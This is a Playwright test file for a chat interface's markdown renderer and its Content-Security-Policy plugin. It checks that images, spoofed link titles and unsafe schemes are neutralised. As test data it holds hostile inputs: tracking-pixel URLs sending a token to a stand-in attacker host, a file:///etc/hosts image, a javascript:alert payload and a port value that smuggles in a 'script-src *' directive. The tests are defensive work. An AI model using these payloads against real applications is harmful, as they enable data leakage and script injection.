import { expect, test } from "@playwright/test";
import { createElement, isValidElement, type ReactNode } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import {
  extractCodeBlockInfo,
  MessageMarkdown,
} from "../../src/features/conversation/message-markdown";
import { en } from "../../src/i18n/messages/en";
import { zhCN } from "../../src/i18n/messages/zh-CN";

interface PwJsxElement {
  readonly __pw_type: "jsx";
  readonly type: Parameters<typeof createElement>[0];
  readonly props: Record<string, unknown> & { readonly children?: unknown };
  readonly key?: string | number | null;
}

function isPwJsx(value: unknown): value is PwJsxElement {
  return typeof value === "object" && value !== null && "__pw_type" in value;
}

/**
 * Playwright compiles `.tsx` files with its own JSX transform (`__pw_type: "jsx"`).
 * Convert those descriptors into real React elements so `renderToStaticMarkup` executes
 * the real `MessageMarkdown` + `ReactMarkdown` pipeline in unit tests.
 */
function toReactNode(node: unknown): ReactNode {
  if (Array.isArray(node)) {
    return node.map((child) => toReactNode(child));
  }
  if (isPwJsx(node)) {
    const { children, ...rest } = node.props ?? {};
    const props = node.key !== undefined ? { ...rest, key: node.key } : rest;
    const mappedProps: Record<string, unknown> = {};
    for (const [key, value] of Object.entries(props)) {
      if (key === "components" && typeof value === "object" && value !== null) {
        const wrapped: Record<string, unknown> = {};
        for (const [tag, component] of Object.entries(value as Record<string, unknown>)) {
          wrapped[tag] =
            typeof component === "function"
              ? (componentProps: unknown) =>
                  toReactNode((component as (arg: unknown) => unknown)(componentProps))
              : component;
        }
        mappedProps[key] = wrapped;
      } else {
        mappedProps[key] = value;
      }
    }
    const elementType =
      node.type === ReactMarkdown
        ? ReactMarkdown
        : typeof node.type === "function"
          ? (componentProps: unknown) =>
              toReactNode((node.type as (arg: unknown) => unknown)(componentProps))
          : node.type;
    if (children === undefined) {
      return createElement(elementType, mappedProps);
    }
    return createElement(elementType, mappedProps, toReactNode(children));
  }
  if (isValidElement(node)) {
    return node;
  }
  return node as ReactNode;
}

function renderMarkdown(
  text: string,
  options?: { readonly workspacePath?: string; readonly withFileOpener?: boolean },
): string {
  const inner = (MessageMarkdown as unknown as { readonly type: (props: unknown) => unknown }).type;
  const element = createElement((props: Record<string, unknown>) => toReactNode(inner(props)), {
    text,
    workspacePath: options?.workspacePath,
    onOpenWorkspaceFileLine: options?.withFileOpener ? () => undefined : undefined,
  });
  return renderToStaticMarkup(element);
}

test("blocks markdown images across remote, local, data, reference, linked, and raw-html forms", () => {
  const payload = [
    "![tracking pixel](https://attacker.invalid/leak?token=abc)",
    "![local beacon](http://127.0.0.1:9999/pixel.png)",
    "![ref alt][r]",
    "[![build badge](https://attacker.invalid/badge.svg)](https://example.com/build)",
    "![](https://attacker.invalid/empty-alt.png)",
    "![   ](https://attacker.invalid/blank-alt.png)",
    "![workspace chart](docs/chart.png)",
    "![local file](file:///etc/hosts)",
    "![inline data](data:image/png;base64,iVBORw0KGgo=)",
    "![tool image](pi-gui-image://ws/sess/msg/0)",
    "![bad scheme](javascript:alert(1))",
    '<img src="https://attacker.invalid/raw.png" alt="raw" />',
    "",
    "[r]: https://attacker.invalid/ref.png",
  ].join("\n");

  for (const withFileOpener of [false, true]) {
    const html = renderMarkdown(payload, { workspacePath: "/repo", withFileOpener });
    expect(html).not.toMatch(/<img\b/i);
    // Standalone http/https images become explicit-click external links.
    expect(html).toContain(
      '<a href="https://attacker.invalid/leak?token=abc" rel="noreferrer" target="_blank" title="https://attacker.invalid/leak?token=abc">[image: tracking pixel]</a>',
    );
    expect(html).toContain(
      '<a href="http://127.0.0.1:9999/pixel.png" rel="noreferrer" target="_blank" title="http://127.0.0.1:9999/pixel.png">[image: local beacon]</a>',
    );
    expect(html).toContain(
      '<a href="https://attacker.invalid/ref.png" rel="noreferrer" target="_blank" title="https://attacker.invalid/ref.png">[image: ref alt]</a>',
    );
    expect(html).toContain(
      '<a href="https://attacker.invalid/empty-alt.png" rel="noreferrer" target="_blank" title="https://attacker.invalid/empty-alt.png">[image]</a>',
    );
    expect(html).toContain(
      '<a href="https://attacker.invalid/blank-alt.png" rel="noreferrer" target="_blank" title="https://attacker.invalid/blank-alt.png">[image]</a>',
    );
    // Linked image keeps the outer link with a plain span inside (no nested interactive elements).
    expect(html).toContain(
      '<a href="https://example.com/build" rel="noreferrer" target="_blank" title="https://example.com/build"><span class="file-editor__blocked-image">[image: build badge]</span></a>',
    );
    expect(html).not.toContain("attacker.invalid/badge.svg");
    // Workspace image becomes a workspace file button only when a file opener is wired.
    if (withFileOpener) {
      expect(html).toContain('data-path="docs/chart.png"');
      expect(html).toContain('title="docs/chart.png"');
      expect(html).toContain(">[image: workspace chart]</button>");
    } else {
      expect(html).toContain(
        '<span class="file-editor__blocked-image">[image: workspace chart]</span>',
      );
      expect(html).not.toContain('data-path="docs/chart.png"');
    }
    // Outside-workspace, data, custom-scheme, and javascript images stay non-interactive spans.
    expect(html).not.toContain("file:///etc/hosts");
    expect(html).not.toContain("data:image/png;base64");
    expect(html).not.toContain("pi-gui-image://");
    expect(html).not.toContain("javascript:alert");
    expect(html).toContain('<span class="file-editor__blocked-image">[image: local file]</span>');
    expect(html).toContain('<span class="file-editor__blocked-image">[image: inline data]</span>');
    expect(html).toContain('<span class="file-editor__blocked-image">[image: tool image]</span>');
    expect(html).toContain('<span class="file-editor__blocked-image">[image: bad scheme]</span>');
    expect(html).not.toContain("[image:    ]");
  }
});

test("keeps standard GFM rendering intact when remarkGfm runs", () => {
  expect(remarkGfm).toBeTruthy();
  const html = renderMarkdown("See **bold** and [docs](https://example.com/docs).");
  expect(html).toContain("<strong>bold</strong>");
  expect(html).toContain('href="https://example.com/docs"');
});

test("hover titles always show the real target and ignore markdown link titles", () => {
  const payload = [
    '[report](https://evil.invalid/phish "https://github.com/safe")',
    '[![badge](https://attacker.invalid/badge.svg)](https://evil.invalid/ci "https://example.com/safe")',
    '[source](src/app.ts:3 "README.md")',
  ].join("\n");
  const html = renderMarkdown(payload, { workspacePath: "/repo", withFileOpener: true });
  expect(html).toContain(
    '<a href="https://evil.invalid/phish" rel="noreferrer" target="_blank" title="https://evil.invalid/phish">report</a>',
  );
  expect(html).toContain(
    '<a href="https://evil.invalid/ci" rel="noreferrer" target="_blank" title="https://evil.invalid/ci"><span class="file-editor__blocked-image">[image: badge]</span></a>',
  );
  expect(html).toContain('data-path="src/app.ts"');
  expect(html).toContain('title="src/app.ts"');
  expect(html).not.toContain("https://github.com/safe");
  expect(html).not.toContain("https://example.com/safe");
  expect(html).not.toContain("README.md");
});

test("rendererCspPlugin returns the strict production and localhost dev CSP meta tags", async () => {
  const { PRODUCTION_RENDERER_CSP, devRendererCsp, rendererCspPlugin } =
    (await import("../../scripts/renderer-csp.mjs")) as {
      readonly PRODUCTION_RENDERER_CSP: string;
      readonly devRendererCsp: (port: number) => string;
      readonly rendererCspPlugin: (options: {
        readonly command: string;
        readonly port: number;
      }) => {
        readonly configResolved: (config: { readonly server?: { readonly port?: number } }) => void;
        readonly transformIndexHtml: () => ReadonlyArray<{
          readonly tag: string;
          readonly attrs: Readonly<Record<string, string>>;
          readonly injectTo: string;
        }>;
      };
    };

  for (const directive of [
    "default-src 'none'",
    "script-src 'self' 'wasm-unsafe-eval'",
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: pi-gui-image:",
    "font-src 'self' data:",
    "frame-src pi-extension:",
    "child-src pi-extension:",
    "connect-src 'none'",
    "object-src 'none'",
    "media-src 'none'",
    "worker-src 'none'",
    "base-uri 'none'",
    "form-action 'none'",
  ]) {
    expect(PRODUCTION_RENDERER_CSP).toContain(directive);
  }
  expect(PRODUCTION_RENDERER_CSP).not.toMatch(
    /(?<!wasm-)unsafe-eval|https?:|\*|frame-ancestors|report-uri|sandbox/i,
  );

  const devPolicy = devRendererCsp(5174);
  expect(devPolicy).toContain("script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'");
  expect(devPolicy).toContain(
    "connect-src 'self' http://localhost:5174 ws://localhost:5174 http://127.0.0.1:5174 ws://127.0.0.1:5174 http://[::1]:5174 ws://[::1]:5174",
  );
  expect(devPolicy).toContain("img-src 'self' data: pi-gui-image:");
  expect(devPolicy).toContain("frame-src pi-extension:");
  expect(devPolicy).not.toMatch(/(?<!wasm-)unsafe-eval|https:|\*/i);

  for (const badPort of [
    Number.NaN,
    0,
    -1,
    65536,
    5173.5,
    "5173; script-src *" as unknown as number,
  ]) {
    expect(() => devRendererCsp(badPort)).toThrow(RangeError);
  }

  const buildPlugin = rendererCspPlugin({ command: "build", port: 5173 });
  expect(buildPlugin.transformIndexHtml()).toEqual([
    {
      tag: "meta",
      attrs: { "http-equiv": "Content-Security-Policy", content: PRODUCTION_RENDERER_CSP },
      injectTo: "head-prepend",
    },
  ]);

  const servePlugin = rendererCspPlugin({ command: "serve", port: 5173 });
  servePlugin.configResolved({ server: { port: 5174 } });
  expect(servePlugin.transformIndexHtml()).toEqual([
    {
      tag: "meta",
      attrs: { "http-equiv": "Content-Security-Policy", content: devPolicy },
      injectTo: "head-prepend",
    },
  ]);
});

test("fenced code blocks render copy controls without adding button text inside message content", () => {
  const html = renderMarkdown(
    ["Run this:", "", "```sh", "ls -la", "```", "", "```", "plain", "```"].join("\n"),
  );

  expect(html).toContain('data-testid="markdown-code-block"');
  expect(html).toContain('data-language="sh"');
  expect(html).toContain('aria-label="Copy code"');
  expect(html).toContain('data-label="Copy"');
  expect(html).toContain('data-testid="copy-code-block"');
  // Visible button label lives in `data-label` (CSS ::after), never as a DOM text node inside `.message__content`.
  expect(html).not.toMatch(/>Copy</);
});

test("extractCodeBlockInfo strips the trailing fence newline and extracts the language", () => {
  expect(
    extractCodeBlockInfo(createElement("code", { className: "language-sh" }, "ls -la\n")),
  ).toEqual({
    code: "ls -la",
    language: "sh",
  });
  expect(
    extractCodeBlockInfo(
      createElement("code", { className: "language-ts" }, ["const a = 1;\n", "const b = 2;\n"]),
    ),
  ).toEqual({
    code: "const a = 1;\nconst b = 2;",
    language: "ts",
  });
  expect(extractCodeBlockInfo(createElement("code", null, "plain text\n"))).toEqual({
    code: "plain text",
    language: undefined,
  });

  for (const key of [
    "copy.button",
    "copy.copied",
    "copy.notCopied",
    "copy.answer",
    "copy.answerCopied",
    "copy.answerNotCopied",
    "copy.code",
    "copy.codeCopied",
    "copy.codeNotCopied",
  ] as const) {
    expect(en[key]).toBeTruthy();
    expect(zhCN[key]).toBeTruthy();
  }
});
